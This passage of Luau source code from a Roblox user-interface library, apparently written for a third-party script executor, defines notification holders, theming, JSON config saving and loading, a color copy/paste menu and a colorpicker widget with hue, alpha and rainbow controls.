        DisplayOrder = 2147483647,
        OnTopOfCoreBlur = true,
        IgnoreGuiInset = true,
        ResetOnSpawn = false
    })

    Library.UnusedHolder = Instances:Create("ScreenGui", {
        Parent = gethui(),
        Name = "\0",
        ZIndexBehavior = Enum.ZIndexBehavior.Global,
        Enabled = false,
        ResetOnSpawn = false
    })

    Library.NotifHolder = Instances:Create("Frame", {
        Parent = Library.Holder.Instance,
        Name = "\0",
        BackgroundTransparency = 1,
        Position = UDim2New(0, 0, 0, 65),
        Size = UDim2New(0, 0, 1, 0),
        BorderColor3 = FromRGB(0, 0, 0),
        BorderSizePixel = 0,
        AutomaticSize = Enum.AutomaticSize.X,
        BackgroundColor3 = FromRGB(255, 255, 255)
    })

    Instances:Create("UIListLayout", {
        Parent = Library.NotifHolder.Instance,
        Name = "\0",
        Padding = UDimNew(0, 12),
        SortOrder = Enum.SortOrder.LayoutOrder
    })

    Instances:Create("UIPadding", {
        Parent = Library.NotifHolder.Instance,
        Name = "\0",
        PaddingTop = UDimNew(0, 12),
        PaddingBottom = UDimNew(0, 12),
        PaddingRight = UDimNew(0, 12),
        PaddingLeft = UDimNew(0, 12)
    })

    Library.Unload = function(self)
        if self.PlaytimeSave then
            pcall(self.PlaytimeSave)
        end

        for Index, Value in self.Connections do
            Value.Connection:Disconnect()
        end

        for Index, Value in self.Threads do
            coroutine.close(Value)
        end

        if self.Holder then
            self.Holder:Clean()
        end

        Library = nil
        getgenv().Library = nil
    end

    Library.GetIcon = function(self, Name)
        if not self.Icons[Name] then
            return
        end

        return getcustomasset(self.Folders.Assets .. "/Icon_" .. Name .. ".png")
    end

    Library.Round = function(self, Number, Float)
        local Multiplier = 1 / (Float or 1)
        return MathFloor(Number * Multiplier) / Multiplier
    end

    Library.Thread = function(self, Function)
        local NewThread = coroutine.create(Function)

        coroutine.wrap(function()
            coroutine.resume(NewThread)
        end)()

        TableInsert(self.Threads, NewThread)
        return NewThread
    end

    Library.SafeCall = function(self, Function, ...)
        local Arguements = { ... }
        local Success, Result = pcall(Function, TableUnpack(Arguements))

        if not Success then
            warn(Result)
            return false
        end

        return Success
    end

    Library.Connect = function(self, Event, Callback, Name)
        Name = Name or StringFormat("connection_number_%s_%s", self.UnnamedConnections + 1, HttpService:GenerateGUID(false))

        local NewConnection = {
            Event = Event,
            Callback = Callback,
            Name = Name,
            Connection = nil
        }

        Library:Thread(function()
            NewConnection.Connection = Event:Connect(Callback)
        end)

        TableInsert(self.Connections, NewConnection)
        return NewConnection
    end

    Library.Disconnect = function(self, Name)
        for _, Connection in self.Connections do
            if Connection.Name == Name then
                Connection.Connection:Disconnect()
                break
            end
        end
    end

    Library.NextFlag = function(self)
        local FlagNumber = self.UnnamedFlags + 1
        return StringFormat("flag_number_%s_%s", FlagNumber, HttpService:GenerateGUID(false))
    end

    Library.AddToTheme = function(self, Item, Properties)

        if typeof(Item) ~= "Instance" then
            Item = Item.Instance or Item
        end

        local ThemeData = {
            Item = Item,
            Properties = Properties,
        }

        for Property, Value in ThemeData.Properties do
            if type(Value) == "string" then
                Item[Property] = self.Theme[Value]
            else
                Item[Property] = Value()
            end
        end

        TableInsert(self.ThemeItems, ThemeData)
        self.ThemeMap[Item] = ThemeData
    end

	Library.ToRich = function(self, Text, Color)
		return `<font color="rgb({MathFloor(Color.R * 255)}, {MathFloor(Color.G * 255)}, {MathFloor(Color.B * 255)})">{Text}</font>`
	end

    Library.GetConfig = function(self)
        local Config = { }

        local Success, Result = Library:SafeCall(function()
            for Index, Value in Library.Flags do
                if type(Value) == "table" and Value.Key then
                    Config[Index] = {Key = tostring(Value.Key), Mode = Value.Mode}
                elseif type(Value) == "table" and Value.Color then
                    Config[Index] = {Color = "#" .. Value.HexValue, Alpha = Value.Alpha, Rainbow = Value.Rainbow}
                else
                    Config[Index] = Value
                end
            end
        end)

        return HttpService:JSONEncode(Config)
    end

    Library.LoadConfig = function(self, Config)
        local Decoded = HttpService:JSONDecode(Config)

        local Success, Result = Library:SafeCall(function()
            for Index, Value in Decoded do
                local SetFunction = Library.SetFlags[Index]

                if not SetFunction then
                    continue
                end

                if type(Value) == "table" and Value.Key then
                    SetFunction(Value)
                elseif type(Value) == "table" and Value.Color then
                    SetFunction(Value.Color, Value.Alpha, Value.Rainbow)
                else
                    SetFunction(Value)
                end
            end
        end)

        return Success, Result
    end

    Library.RefreshConfigsList = function(self, Element)
        local List = { }
        local ReturnList = { }

        List = listfiles(Library.Folders.Configs)

        for Index = 1, #List do
            local File = List[Index]

            if File:sub(-5) == ".json" then
                local Position = File:find(".json", 1, true)
                local StartPosition = Position

                local Character = File:sub(Position, Position)
                while Character ~= "/" and Character ~= "\\" and Character ~= "" do
                    Position = Position - 1
                    Character = File:sub(Position, Position)
                end

                if Character == "/" or Character == "\\" then
                    TableInsert(ReturnList, File:sub(Position + 1, StartPosition - 1))
                end
            end
        end

        Element:Refresh(ReturnList)
    end

    Library.ChangeItemTheme = function(self, Item, Properties)
        Item = Item.Instance or Item

        if not self.ThemeMap[Item] then
            return
        end

        self.ThemeMap[Item].Properties = Properties
        self.ThemeMap[Item] = self.ThemeMap[Item]
    end

    Library.ChangeTheme = function(self, Theme, Color)
        self.Theme[Theme] = Color

        for _, Item in self.ThemeItems do
            for Property, Value in Item.Properties do
                if type(Value) == "string" and Value == Theme then
                    Item.Item[Property] = Color
                elseif type(Value) == "function" then
                    Item.Item[Property] = Value()
                end
            end
        end
    end

    Library.IsMouseOverFrame = function(self, Frame)
        Frame = Frame.Instance

        local MousePosition = Vector2New(Mouse.X, Mouse.Y)

        return MousePosition.X >= Frame.AbsolutePosition.X and MousePosition.X <= Frame.AbsolutePosition.X + Frame.AbsoluteSize.X
        and MousePosition.Y >= Frame.AbsolutePosition.Y and MousePosition.Y <= Frame.AbsolutePosition.Y + Frame.AbsoluteSize.Y
    end

    Library.GetDarkerColor = function(self, Color, Increment)
        local Hue, Saturation, Value = Color:ToHSV()
        return FromHSV(Hue, Saturation, Value / Increment)
    end

    do

        Library.ColorClipboard = nil

        Library.GetColorMenu = function(self)
            if Library.ColorMenu then
                return Library.ColorMenu
            end

            local Menu = { Target = nil, IsOpen = false }
            local Items = { }
            local Z = 200

            Items["Window"] = Instances:Create("Frame", {
                Theme = {BackgroundColor3 = "Background"},
                Parent = Library.UnusedHolder.Instance,
                Name = "\0",
                Visible = false,
                Size = UDim2New(0, 120, 0, 52),
                BorderSizePixel = 0,
                ZIndex = Z,
                BackgroundColor3 = Library.Theme["Background"]
            })

            Instances:Create("UIStroke", {
                Theme = {Color = "Outline"},
                Parent = Items["Window"].Instance,
                Name = "\0",
                Color = Library.Theme["Outline"],
                LineJoinMode = Enum.LineJoinMode.Miter,
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border
            })
            Instances:Create("UIStroke", {
                Theme = {Color = "Border"},
                Parent = Items["Window"].Instance,
                Name = "\0",
                Color = Library.Theme["Border"],
                LineJoinMode = Enum.LineJoinMode.Miter,
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                BorderOffset = UDimNew(0, 1)
            })
            Instances:Create("UIListLayout", {
                Parent = Items["Window"].Instance,
                Name = "\0",
                Padding = UDimNew(0, 2),
                SortOrder = Enum.SortOrder.LayoutOrder
            })

            local Rows = { }

            local RunRow = function(Row)
                if Menu.RunAt and os.clock() - Menu.RunAt < 0.3 then return end
                if Row.IsEnabled and not Row.IsEnabled() then return end

                Menu.RunAt = os.clock()
                Library:SafeCall(Row.Callback)
                Menu:Close()
            end

            local AddButton = function(Text, Callback, IsEnabled)
                local Button = Instances:Create("TextButton", {
                    Parent = Items["Window"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 0, 25),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    ZIndex = Z + 1,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local Label = Instances:Create("TextLabel", {
                    Parent = Button.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Text,
                    AnchorPoint = Vector2New(0, 0.5),
                    Size = UDim2New(1, -20, 0, 15),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 10, 0.5, -1),
                    BorderSizePixel = 0,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextSize = 12,
                    ZIndex = Z + 3,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })  Label:AddToTheme({TextColor3 = function()
                    return Library.Theme["Text"]
                end})

                local Background = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Hovered Element"},
                    Parent = Button.Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    ZIndex = Z + 2,
                    BackgroundColor3 = Library.Theme["Hovered Element"]
                })

                local Row = { Button = Button, Callback = Callback, IsEnabled = IsEnabled, Hover = false }
                TableInsert(Rows, Row)

                Button:OnHover(function()
                    Row.Hover = true
                    if IsEnabled and not IsEnabled() then return end
                    Background:Tween(nil, {BackgroundTransparency = 0})
                end)
                Button:OnHoverLeave(function()
                    Row.Hover = false
                    Background:Tween(nil, {BackgroundTransparency = 1})
                end)

                Button:Connect("MouseButton1Click", function()
                    if not Menu.IsOpen then return end
                    RunRow(Row)
                end)

                return Label
            end

            AddButton("Copy color", function()
                local Target = Menu.Target
                if not Target then return end

                Library.ColorClipboard = { Color = Target.Color, Alpha = Target.Alpha }
            end)

            local PasteLabel = AddButton("Paste color", function()
                local Target = Menu.Target
                local Clip = Library.ColorClipboard
                if not Target or not Clip then return end

                if Target.Rainbow then
                    Target:SetRainbow(false)
                end
                Target:Set(Clip.Color, Clip.Alpha)
            end, function()
                return Library.ColorClipboard ~= nil
            end)

            function Menu:Close()
                Menu.IsOpen = false
                Menu.Target = nil
                for _, Row in Rows do Row.Hover = false end
                Items["Window"].Instance.Visible = false
                Items["Window"].Instance.Parent = Library.UnusedHolder.Instance
            end

            function Menu:Open(Target)
                Menu.Target = Target
                Menu.IsOpen = true
                Menu.OpenedAt = os.clock()
                for _, Row in Rows do Row.Hover = false end

                PasteLabel.Instance.TextTransparency = Library.ColorClipboard and 0 or 0.5

                local Window = Items["Window"].Instance
                local MousePos = UserInputService:GetMouseLocation()
                local Camera = Workspace.CurrentCamera
                local Viewport = Camera and Camera.ViewportSize or Vector2New(1920, 1080)

                Window.Parent = Library.Holder.Instance
                Window.Position = UDim2New(
                    0, MathClamp(MousePos.X + 4, 0, math.max(Viewport.X - Window.AbsoluteSize.X - 4, 0)),
                    0, MathClamp(MousePos.Y + 4, 0, math.max(Viewport.Y - Window.AbsoluteSize.Y - 4, 0))
                )
                Window.Visible = true
            end

            Library:Connect(UserInputService.InputBegan, function(Input)
                if not Menu.IsOpen then return end
                if Input.UserInputType ~= Enum.UserInputType.MouseButton1 and Input.UserInputType ~= Enum.UserInputType.MouseButton2 then
                    return
                end

                local Hovered
                for _, Row in Rows do
                    if Row.Hover then
                        Hovered = Row
                        break
                    end
                end

                if Hovered then
                    if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                        RunRow(Hovered)
                    end
                    return
                end

                if os.clock() - (Menu.OpenedAt or 0) < 0.15 then return end

                Menu:Close()
            end)

            Library.ColorMenu = Menu
            return Menu
        end

        Library.CreateColorpicker = function(self, Data)
            local Colorpicker = {
                Flag = Data.Flag,

                Hue = 0,
                Saturation = 0,
                Value = 0,

                Alpha = 0,

                Color = FromRGB(255, 255, 255),
                HexValue = "#ffffff",

                Rainbow = false,

                IsOpen = false
            }

            local Items = { } do
                Items["ColorpickerButton"] = Instances:Create("TextButton", {
                    Parent = Data.Parent.Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    Size = UDim2New(0, 20, 0, 11),
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["ColorpickerButton"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["ColorpickerWindow"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.UnusedHolder.Instance,
                    Name = "\0",
                    Visible = false,
                    Position = UDim2New(0, 1123, 0, 238),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 192, 0, 232),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["Alpha"] = Instances:Create("TextButton", {
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 8, 1, -29),
                    Size = UDim2New(1, -16, 0, 15),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 240, 123)
                })

                Items["Checkers"] = Instances:Create("ImageLabel", {
                    Parent = Items["Alpha"].Instance,
                    Name = "\0",
                    ScaleType = Enum.ScaleType.Tile,
                    BorderColor3 = FromRGB(0, 0, 0),
                    TileSize = UDim2New(0, 6, 0, 6),
                    Image = "http://www.roblox.com/asset/?id=18274452449",
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 1, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Checkers"].Instance,
                    Name = "\0",
                    Transparency = NumSequence{NumSequenceKeypoint(0, 1), NumSequenceKeypoint(0.37, 0.5), NumSequenceKeypoint(1, 0)}
                })

                Items["AlphaDragger"] = Instances:Create("Frame", {
                    Parent = Items["Alpha"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 1, 1, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["AlphaDragger"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Items["Palette"] = Instances:Create("TextButton", {
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    Position = UDim2New(0, 8, 0, 8),
                    Size = UDim2New(1, -39, 1, -58),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 240, 123)
                })

                Items["Saturation"] = Instances:Create("Frame", {
                    Parent = Items["Palette"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 1, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Saturation"].Instance,
                    Name = "\0",
                    Transparency = NumSequence{NumSequenceKeypoint(0, 1), NumSequenceKeypoint(1, 0)}
                })

                Items["Value"] = Instances:Create("Frame", {
                    Parent = Items["Palette"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 1, 1, 1),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(0, 0, 0)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Value"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Transparency = NumSequence{NumSequenceKeypoint(0, 1), NumSequenceKeypoint(1, 0)}
                })

                Items["PaletteDragger"] = Instances:Create("Frame", {
                    Parent = Items["Palette"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 5, 0, 5),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 3, 0, 3),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["PaletteDragger"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Items["Hue"] = Instances:Create("TextButton", {
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, -8, 0, 8),
                    Size = UDim2New(0, 15, 1, -58),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["HueInline"] = Instances:Create("TextButton", {
                    Parent = Items["Hue"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["HueInline"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 0, 0)), RGBSequenceKeypoint(0.17, FromRGB(255, 255, 0)), RGBSequenceKeypoint(0.33, FromRGB(0, 255, 0)), RGBSequenceKeypoint(0.5, FromRGB(0, 255, 255)), RGBSequenceKeypoint(0.67, FromRGB(0, 0, 255)), RGBSequenceKeypoint(0.83, FromRGB(255, 0, 255)), RGBSequenceKeypoint(1, FromRGB(255, 0, 0))}
                })

                Items["HueDragger"] = Instances:Create("Frame", {
                    Parent = Items["HueInline"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 1),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["HueDragger"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Items["RainbowButton"] = Instances:Create("TextButton", {
                    Parent = Items["ColorpickerWindow"].Instance,
                    Name = "\0",
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 8, 1, -8),
                    Size = UDim2New(1, -16, 0, 13),
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["RainbowIndicator"] = Instances:Create("Frame", {
                    Parent = Items["RainbowButton"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 0, 0.5, 0),
                    Size = UDim2New(0, 9, 0, 9),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element 2"]
                })  Items["RainbowIndicator"]:AddToTheme({BackgroundColor3 = function()
                    return Library.Theme["Element 2"]
                end})

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["RainbowIndicator"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Items["RainbowText"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["RainbowButton"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    Text = "Rainbow",
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 17, 0.5, -2),
                    Size = UDim2New(0, 0, 0, 13),
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })
            end

            function Colorpicker:Get()
                return Colorpicker.Color, Colorpicker.Alpha
            end

            function Colorpicker:Update(IsFromAlpha, Instant)
                local Hue, Saturation, Value = Colorpicker.Hue, Colorpicker.Saturation, Colorpicker.Value
                Colorpicker.Color = FromHSV(Hue, Saturation, Value)
                Colorpicker.HexValue = Colorpicker.Color:ToHex()

                Library.Flags[Colorpicker.Flag] = {
                    Alpha = Colorpicker.Alpha,
                    Color = Colorpicker.Color,
                    HexValue = Colorpicker.HexValue,
                    Rainbow = Colorpicker.Rainbow
                }

                if Instant then
                    Items["ColorpickerButton"].Instance.BackgroundColor3 = Colorpicker.Color
                    Items["Palette"].Instance.BackgroundColor3 = FromHSV(Hue, 1, 1)

                    if not IsFromAlpha then
                        Items["Alpha"].Instance.BackgroundColor3 = Colorpicker.Color
                    end
                else
                    Items["ColorpickerButton"]:Tween(nil, {BackgroundColor3 = Colorpicker.Color})
                    Items["Palette"]:Tween(nil, {BackgroundColor3 = FromHSV(Hue, 1, 1)})

                    if not IsFromAlpha then
                        Items["Alpha"]:Tween(nil, {BackgroundColor3 = Colorpicker.Color})
                    end
                end

                if Data.Callback then
                    Library:SafeCall(Data.Callback, Colorpicker.Color, Colorpicker.Alpha)
                end
            end

            local CompareVectors = function(PointA, PointB)
                return (PointA.X < PointB.X) or (PointA.Y < PointB.Y)
            end

            local IsClipped = function(Object, Column)
                local Parent = Column

                local BoundryTop = Parent.AbsolutePosition
                local BoundryBottom = BoundryTop + Parent.AbsoluteSize

                local Top = Object.AbsolutePosition
                local Bottom = Top + Object.AbsoluteSize

                return CompareVectors(Top, BoundryTop) or CompareVectors(BoundryBottom, Bottom)
            end

            Items["ColorpickerButton"]:Connect("Changed", function(Property)
                if Property == "AbsolutePosition" and Colorpicker.IsOpen then
                    Colorpicker.IsOpen = not IsClipped(Items["ColorpickerButton"].Instance, Data.Section.Items["Outline"].Instance.Parent)
                    Items["ColorpickerWindow"].Instance.Visible = Colorpicker.IsOpen
                end
            end)

            local SlidingPalette = false
            local PaletteChanged

            function Colorpicker:SlidePalette(Input)
                if not Input or not SlidingPalette then
                    return
                end

                local ValueX = MathClamp(1 - (Input.Position.X - Items["Palette"].Instance.AbsolutePosition.X) / Items["Palette"].Instance.AbsoluteSize.X, 0, 1)
                local ValueY = MathClamp(1 - (Input.Position.Y - Items["Palette"].Instance.AbsolutePosition.Y) / Items["Palette"].Instance.AbsoluteSize.Y, 0, 1)

                Colorpicker.Saturation = ValueX
                Colorpicker.Value = ValueY

                local SlideX = MathClamp((Input.Position.X - Items["Palette"].Instance.AbsolutePosition.X) / Items["Palette"].Instance.AbsoluteSize.X, 0, 0.98)
                local SlideY = MathClamp((Input.Position.Y - Items["Palette"].Instance.AbsolutePosition.Y) / Items["Palette"].Instance.AbsoluteSize.Y, 0, 0.98)

                Items["PaletteDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(SlideX, 0, SlideY, 0)})
                Colorpicker:Update()
            end

            local SlidingHue = false
            local HueChanged

            function Colorpicker:SlideHue(Input)
                if not Input or not SlidingHue then
                    return
                end

                local ValueY = MathClamp((Input.Position.Y - Items["Hue"].Instance.AbsolutePosition.Y) / Items["Hue"].Instance.AbsoluteSize.Y, 0, 1)

                Colorpicker.Hue = ValueY

                local SlideY = MathClamp((Input.Position.Y - Items["Hue"].Instance.AbsolutePosition.Y) / Items["Hue"].Instance.AbsoluteSize.Y, 0, 0.995)

                Items["HueDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(0, 0, SlideY, 0)})
                Colorpicker:Update()
            end

            local SlidingAlpha = false
            local AlphaChanged

            function Colorpicker:SlideAlpha(Input)
                if not Input or not SlidingAlpha then
                    return
                end

                local ValueX = MathClamp((Input.Position.X - Items["Alpha"].Instance.AbsolutePosition.X) / Items["Alpha"].Instance.AbsoluteSize.X, 0, 1)

                Colorpicker.Alpha = ValueX

                local SlideX = MathClamp((Input.Position.X - Items["Alpha"].Instance.AbsolutePosition.X) / Items["Alpha"].Instance.AbsoluteSize.X, 0, 0.995)

                Items["AlphaDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(SlideX, 0, 0, 0)})
                Colorpicker:Update(true)
            end

            local Debounce = false
            local RenderStepped

            function Colorpicker:SetOpen(Bool)
                if Debounce then
                    return
                end

                Colorpicker.IsOpen = Bool

                Debounce = true

                if Colorpicker.IsOpen then
                    Items["ColorpickerWindow"].Instance.Visible = true
                    Items["ColorpickerWindow"].Instance.Parent = Library.Holder.Instance

                    RenderStepped = RunService.RenderStepped:Connect(function()
                        Items["ColorpickerWindow"].Instance.Position = UDim2New(
                            0,
                            Items["ColorpickerButton"].Instance.AbsolutePosition.X,
                            0,
                            Items["ColorpickerButton"].Instance.AbsolutePosition.Y + Items["ColorpickerButton"].Instance.AbsoluteSize.Y + 65
                        )
                    end)

                    for Index, Value in Library.OpenFrames do
                        Value:SetOpen(false)
                    end

                    Library.OpenFrames[Colorpicker] = Colorpicker
                else
                    if Library.OpenFrames[Colorpicker] then
                        Library.OpenFrames[Colorpicker] = nil
                    end

                    if RenderStepped then
                        RenderStepped:Disconnect()
                        RenderStepped = nil
                    end
                end

                local Descendants = Items["ColorpickerWindow"].Instance:GetDescendants()
                TableInsert(Descendants, Items["ColorpickerWindow"].Instance)

                local NewTween

                for Index, Value in Descendants do
                    local TransparencyProperty = Tween:GetProperty(Value)

                    if not TransparencyProperty then
                        continue
                    end

                    if type(TransparencyProperty) == "table" then
                        for _, Property in TransparencyProperty do
                            NewTween = Tween:FadeItem(Value, Property, Bool, Library.FadeSpeed)
                        end
                    else
                        NewTween = Tween:FadeItem(Value, TransparencyProperty, Bool, Library.FadeSpeed)
                    end
                end

                NewTween.Tween.Completed:Connect(function()
                    Debounce = false
                    Items["ColorpickerWindow"].Instance.Visible = Colorpicker.IsOpen
                    task.wait(0.2)
                    Items["ColorpickerWindow"].Instance.Parent = not Colorpicker.IsOpen and Library.UnusedHolder.Instance or Library.Holder.Instance
                end)
            end

            local RainbowEntry

            function Colorpicker:SetRainbow(Bool)
                Colorpicker.Rainbow = Bool

                if Bool then
                    Items["RainbowIndicator"]:ChangeItemTheme({BackgroundColor3 = "Accent"})
                    Items["RainbowIndicator"]:Tween(nil, {BackgroundColor3 = Library.Theme.Accent})

                    if Colorpicker.Saturation < 0.2 or Colorpicker.Value < 0.2 then
                        Colorpicker.Saturation = 1
                        Colorpicker.Value = 1
                        Items["PaletteDragger"].Instance.Position = UDim2New(0, 0, 0, 0)
                    end

                    if not RainbowEntry then
                        RainbowEntry = {
                            Connection = RunService.RenderStepped:Connect(function()
                                Colorpicker.Hue = (os.clock() * Library.RainbowSpeed) % 1
                                Items["HueDragger"].Instance.Position = UDim2New(0, 0, MathClamp(Colorpicker.Hue, 0, 0.995), 0)
                                Colorpicker:Update(false, true)
                            end)
                        }

                        TableInsert(Library.Connections, RainbowEntry)
                    end
                else
                    Items["RainbowIndicator"]:ChangeItemTheme({BackgroundColor3 = function()
                        return Library.Theme["Element 2"]
                    end})
                    Items["RainbowIndicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element 2"]})

                    if RainbowEntry then
                        RainbowEntry.Connection:Disconnect()

                        local Index = TableFind(Library.Connections, RainbowEntry)
                        if Index then
                            TableRemove(Library.Connections, Index)
                        end

                        RainbowEntry = nil
                        Colorpicker:Update()
                    end
                end
            end

            function Colorpicker:Set(Color, Alpha, Rainbow)
                if type(Color) == "table" then
                    Alpha = Color[4]
                    Color = FromRGB(Color[1], Color[2], Color[3])
                elseif type(Color) == "string" then
                    Color = FromHex(Color)
                end

                Colorpicker.Hue, Colorpicker.Saturation, Colorpicker.Value = Color:ToHSV()
                Colorpicker.Alpha = Alpha or 0

                local PaletteValueX = MathClamp(1 - Colorpicker.Saturation, 0, 0.98)
                local PaletteValueY = MathClamp(1 - Colorpicker.Value, 0, 0.98)

                local AlphaPositionX = MathClamp(Colorpicker.Alpha, 0, 0.99)

                local HuePositionY = MathClamp(Colorpicker.Hue, 0, 0.99)

                Items["PaletteDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(PaletteValueX, 0, PaletteValueY, 0)})
